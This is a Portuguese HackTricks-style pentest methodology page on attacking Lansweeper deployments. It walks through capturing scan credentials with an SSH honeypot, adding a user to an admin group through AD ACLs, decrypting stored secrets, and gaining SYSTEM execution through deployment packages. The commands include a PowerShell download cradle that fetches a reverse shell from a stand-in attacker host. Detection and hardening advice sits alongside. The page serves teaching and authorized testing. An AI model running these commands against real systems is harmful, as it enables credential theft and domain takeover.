# <span class="translation-source-anchor" id="lansweeper-abuse-credential-harvesting-secrets-decryption-and-deployment-rce"></span>Abuso do Lansweeper: coleta de credenciais, descriptografia de segredos e execução remota de código por implantação

{{#include ../../banners/hacktricks-training.md}}

O Lansweeper é uma plataforma de descoberta e inventário de ativos de TI, geralmente implantada no Windows e integrada ao Active Directory. As credenciais configuradas no Lansweeper são usadas pelos mecanismos de verificação para autenticar-se em ativos por protocolos como SSH, SMB/WMI e WinRM. Configurações incorretas frequentemente permitem:

- Interceptar credenciais redirecionando um alvo de verificação para um host controlado por um invasor (honeypot)
- Abusar de ACLs do AD expostas por grupos relacionados ao Lansweeper para obter acesso remoto
- Descriptografar segredos configurados no Lansweeper no próprio host (strings de conexão e credenciais de verificação armazenadas)
- Executar código em endpoints gerenciados por meio do recurso Deployment (geralmente executado como SYSTEM)

Esta página resume fluxos de trabalho e comandos práticos que invasores podem usar para explorar esses comportamentos durante operações de segurança.

## <span class="translation-source-anchor" id="1-harvest-scanning-credentials-via-honeypot-ssh-example"></span>1) Coletar credenciais de verificação por meio de um honeypot (exemplo com SSH)

Ideia: crie um alvo de verificação que aponte para seu host e associe a ele credenciais de verificação existentes. Quando a verificação for executada, o Lansweeper tentará se autenticar com essas credenciais, e seu honeypot as capturará.<sup>[[1]](#references)</sup>

Visão geral das etapas (interface Web):
- Verificação → Alvos de verificação → Adicionar alvo de verificação
  - Tipo: Intervalo de IP (ou IP único) = seu IP da VPN
  - Configure a porta SSH para uma porta acessível (por exemplo, 2022, se a 22 estiver bloqueada)
  - Desative o agendamento e planeje iniciar manualmente
- Verificação → Credenciais de verificação → confirme que existem credenciais de Linux/SSH; associe-as ao novo alvo (ative todas conforme necessário)
- Clique em “Verificar agora” no alvo
- Execute um honeypot SSH e obtenha o nome de usuário/senha da tentativa

Exemplo com sshesame:<sup>[[2]](#references)</sup>

```yaml
# sshesame.yaml
server:
  listen_address: 0.0.0.0:2022
```

```bash
# Prefer a current release/container; the package in Debian-derived repositories may be stale
sshesame -config sshesame.yaml

# Or run the maintained container image
docker run --rm -it -p 2022:2022 \
  -v "$PWD/sshesame.yaml:/config.yaml:ro" ghcr.io/jaksi/sshesame
# Expect client banner similar to RebexSSH and cleartext creds
# authentication for user "svc_inventory_lnx" with password "<password>" accepted
# connection with client version "SSH-2.0-RebexSSH_5.0.x" established
```

Valide as credenciais capturadas nos serviços do DC:

```bash
# SMB/LDAP/WinRM checks (NetExec)
netexec smb   inventory.sweep.vl -u svc_inventory_lnx -p '<password>'
netexec ldap  inventory.sweep.vl -u svc_inventory_lnx -p '<password>'
netexec winrm inventory.sweep.vl -u svc_inventory_lnx -p '<password>'
```

Observações
- Outros protocolos não são equivalentes: um listener de SMB/WinRM normalmente obtém uma resposta a um desafio NTLM, e não uma senha em texto simples. Quebrá-la ou retransmiti-la depende das proteções do protocolo negociado; consulte [ataques de envenenamento de rede e retransmissão](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md). A autenticação SSH por senha costuma ser o caso mais simples de obtenção de texto simples.
- A autenticação SSH por chave pública revela o nome de usuário e a impressão digital da chave pública para o servidor, **não** a chave privada nem sua frase secreta. Recupere as credenciais vinculadas à chave do servidor Lansweeper comprometido, em vez de esperar que um honeypot as revele.<sup>[[2]](#references)</sup>
- Muitos scanners se identificam com banners de cliente distintos (por exemplo, RebexSSH) e tentam executar comandos inofensivos (uname, whoami etc.).

### <span class="translation-source-anchor" id="credential-selection-order-matters"></span>A ordem de seleção das credenciais importa

Em uma nova verificação, o Lansweeper tenta primeiro a credencial que obteve êxito por último para esse ativo, depois as credenciais mapeadas explicitamente, na ordem configurada, e, por fim, a credencial global do mesmo tipo. Um honeypot que aceita a primeira autenticação por senha normalmente não observará as credenciais de fallback posteriores; durante uma avaliação autorizada do caminho das credenciais, registre e rejeite as tentativas se o objetivo for verificar a sequência completa de fallback.<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="2-ad-acl-abuse-gain-remote-access-by-adding-yourself-to-an-app-admin-group"></span>2) Abuso de ACLs do AD: obtenha acesso remoto adicionando-se a um grupo de administradores de aplicativos

Use o BloodHound para enumerar os direitos efetivos da conta comprometida. Uma descoberta comum é um grupo específico do scanner ou do aplicativo (por exemplo, “Lansweeper Discovery”) com GenericAll sobre um grupo privilegiado (por exemplo, “Lansweeper Admins”). Se o grupo privilegiado também for membro de “Remote Management Users”, o WinRM ficará disponível assim que nos adicionarmos.<sup>[[1]](#references)[[5]](#references)</sup>

Exemplos de coleta:

```bash
# NetExec collection with LDAP
netexec ldap inventory.sweep.vl -u svc_inventory_lnx -p '<password>' --bloodhound -c All --dns-server <DC_IP>

# RustHound-CE collection (zip for BH CE import)
rusthound-ce --domain sweep.vl -u svc_inventory_lnx -p '<password>' -c All --zip
```

Explore o GenericAll no grupo com o BloodyAD (Linux):<sup>[[4]](#references)</sup>

```bash
# Add our user into the target group
bloodyAD --host inventory.sweep.vl -d sweep.vl -u svc_inventory_lnx -p '<password>' \
  add groupMember "Lansweeper Admins" svc_inventory_lnx

# Confirm WinRM access if the group grants it
netexec winrm inventory.sweep.vl -u svc_inventory_lnx -p '<password>'
```

Em seguida, obtenha um shell interativo:

```bash
evil-winrm -i inventory.sweep.vl -u svc_inventory_lnx -p '<password>'
```

Dica: as operações Kerberos dependem do horário. Se ocorrer KRB_AP_ERR_SKEW, sincronize primeiro com o DC:

```bash
sudo ntpdate <dc-fqdn-or-ip>   # or rdate -n <dc-ip>
```

## <span class="translation-source-anchor" id="3-decrypt-lansweeper-configured-secrets-on-the-host"></span>3) Descriptografe os segredos configurados pelo Lansweeper no host

No servidor Lansweeper, o site ASP.NET normalmente armazena uma string de conexão criptografada e uma chave simétrica usada pelo aplicativo. Com o acesso local adequado, você pode descriptografar a string de conexão com o banco de dados e, em seguida, extrair as credenciais de verificação armazenadas.<sup>[[1]](#references)</sup>

Locais típicos:
- Configuração Web: `C:\Program Files (x86)\Lansweeper\Website\web.config`
  - `<connectionStrings configProtectionProvider="DataProtectionConfigurationProvider">` … `<EncryptedData>…`
- Chave do aplicativo: `C:\Program Files (x86)\Lansweeper\Key\Encryption.txt`

Use o SharpLansweeperDecrypt para automatizar a descriptografia e a extração das credenciais armazenadas. Sem argumentos, o executável atual descriptografa `web.config`, conecta-se ao banco de dados e extrai todas as credenciais de verificação configuradas; `-e` também permite a descriptografia offline/manual quando já estão disponíveis um valor criptografado e o arquivo de chave:<sup>[[3]](#references)</sup>

```powershell
# Automatic: use the default web.config and Encryption.txt locations
.\SharpLansweeperDecrypt.exe

# Manual: decrypt one database value with an explicit key file
.\SharpLansweeperDecrypt.exe -e '<encrypted-base64-value>' `
  -p 'C:\Program Files (x86)\Lansweeper\Key\Encryption.txt'

# The repository also provides LansweeperDecrypt.ps1 when loading .NET tooling is unsuitable
powershell -ExecutionPolicy Bypass -File .\LansweeperDecrypt.ps1
```

A saída esperada inclui os detalhes da conexão com o banco de dados e credenciais de verificação em texto simples, como contas Windows e Linux usadas em todo o ambiente. Essas contas costumam ter privilégios locais elevados nos hosts do domínio:

```text
Inventory Windows  SWEEP\svc_inventory_win  <StrongPassword!>
Inventory Linux    svc_inventory_lnx        <StrongPassword!>
```

Use as credenciais de verificação do Windows recuperadas para obter acesso privilegiado:

```bash
netexec winrm inventory.sweep.vl -u svc_inventory_win -p '<StrongPassword!>'
# Typically local admin on the Lansweeper-managed host; often Administrators on DCs/servers
```

## <span class="translation-source-anchor" id="4-lansweeper-deployment--system-rce"></span>4) Implantação do Lansweeper → RCE como SYSTEM

Como membro de “Lansweeper Admins”, a interface Web expõe as opções Deployment e Configuration. Em Deployment → Pacotes de implantação, você pode criar pacotes que executam comandos arbitrários nos ativos visados. O Lansweeper usa uma credencial de verificação administrativa para acessar o Agendador de Tarefas e o `C$` do destino e, em seguida, cria uma tarefa para a implantação. Quando o pacote usa o modo de execução **Conta do sistema** , a carga útil é executada como `NT AUTHORITY\SYSTEM`; outros modos de execução podem usar a credencial de verificação mapeada ou o usuário conectado no momento, portanto, verifique o modo selecionado em vez de presumir que seja SYSTEM.<sup>[[1]](#references)[[7]](#references)</sup>

Etapas gerais:
- Crie um novo pacote de implantação que execute um comando de uma linha do PowerShell ou do cmd (shell reverso, criação de usuário etc.).
- Selecione o ativo desejado (por exemplo, o DC/host onde o Lansweeper é executado) e clique em Implantar/Executar agora.
- Obtenha seu shell como SYSTEM.

Exemplos de cargas úteis (PowerShell):

```powershell
# Simple test
powershell -nop -w hidden -c "whoami > C:\Windows\Temp\ls_whoami.txt"

# Reverse shell example (adapt to your listener)
powershell -nop -w hidden -c "IEX(New-Object Net.WebClient).DownloadString('http://<attacker>/rs.ps1')"
```

OPSEC
- As ações de implantação geram muito ruído e deixam registros no Lansweeper e nos logs de eventos do Windows. Use com cautela.

### <span class="translation-source-anchor" id="deployment-artifacts-and-a-second-credential-exposure-point"></span>Artefatos de implantação e um segundo ponto de exposição de credenciais

O scanner grava o executável de implantação em `C:\Windows\LSDeployment` por meio de `C$`. Os arquivos do pacote normalmente são lidos de `DefaultPackageShare$`, cujo diretório correspondente é `C:\Program Files (x86)\Lansweeper\PackageShare`, ou de um compartilhamento de pacotes específico para o intervalo de IPs. É importante observar que a documentação do Lansweeper informa que a credencial do compartilhamento de pacotes é armazenada em **formato criptografado reversível no registro de cada computador que recebe uma implantação**. Trate um endpoint gerenciado comprometido como um possível ponto de exposição da conta do compartilhamento e, ao reconstruir a atividade do Lansweeper, inspecione o diretório de implantação, o histórico de tarefas agendadas e os compartilhamentos de pacotes configurados.<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="detection-and-hardening"></span>Detecção e reforço da segurança

- Restrinja ou remova enumerações SMB anônimas. Monitore a ciclagem de RID e o acesso anômalo aos compartilhamentos do Lansweeper.
- Controles de saída: bloqueie ou restrinja rigorosamente o tráfego SSH/SMB/WinRM de saída dos hosts do scanner. Gere alertas para portas não padrão (por exemplo, 2022) e banners de cliente incomuns, como Rebex.
- Proteja `Website\\web.config` e `Key\\Encryption.txt`. Armazene os segredos em um cofre externo e faça a rotação em caso de exposição. Considere contas de serviço com privilégios mínimos e gMSA quando viável.
- Monitoramento do AD: gere alertas para alterações em grupos relacionados ao Lansweeper (por exemplo, “Lansweeper Admins”, “Remote Management Users”) e para alterações de ACL que concedam permissões GenericAll/Write sobre a associação a grupos privilegiados.
- Audite criações, alterações e execuções de pacotes de implantação e correlacione novas tarefas agendadas remotas com gravações em `C:\Windows\LSDeployment`; gere alertas para pacotes que iniciem `cmd.exe`/`powershell.exe` ou conexões de saída inesperadas.
- Conceda às credenciais do compartilhamento de pacotes apenas a permissão **Leitura e execução** e nunca as reutilize para administração. Prefira o inventário baseado em agente quando viável: se todos os computadores forem verificados por um agente e o módulo de implantação não for usado, o Lansweeper não precisará armazenar credenciais de verificação dos computadores.<sup>[[6]](#references)[[7]](#references)</sup>

## <span class="translation-source-anchor" id="related-topics"></span>Tópicos relacionados
- [Enumeração SMB/LSA/SAMR e ciclo de RIDs](../../network-services-pentesting/pentesting-smb/rpcclient-enumeration.md)
- [Autenticação Kerberos e considerações sobre desvio do relógio](kerberos-authentication.md)
- [Análise de caminhos no BloodHound](bloodhound.md)
- [Uso do WinRM e movimentação lateral](../lateral-movement/winrm.md)



## <span class="translation-source-anchor" id="references"></span>Referências
- [1] [HTB: Sweep — Abusando da verificação do Lansweeper, das ACLs do AD e de segredos para dominar um controlador de domínio (0xdf)](https://0xdf.gitlab.io/2025/08/14/htb-sweep.html)
- [2] [sshesame (honeypot de SSH)](https://github.com/jaksi/sshesame)
- [3] [SharpLansweeperDecrypt](https://github.com/Yeeb1/SharpLansweeperDecrypt)
- [4] [BloodyAD](https://github.com/CravateRouge/bloodyAD)
- [5] [BloodHound CE](https://github.com/SpecterOps/BloodHound)
- [6] [Criar e mapear credenciais de verificação — Lansweeper Classic](https://docs.lansweeper.com/classic/docs/create-and-map-scanning-credentials)
- [7] [Requisitos de implantação — Lansweeper Classic](https://docs.lansweeper.com/classic/docs/deployment-requirements)
{{#include ../../banners/hacktricks-training.md}}
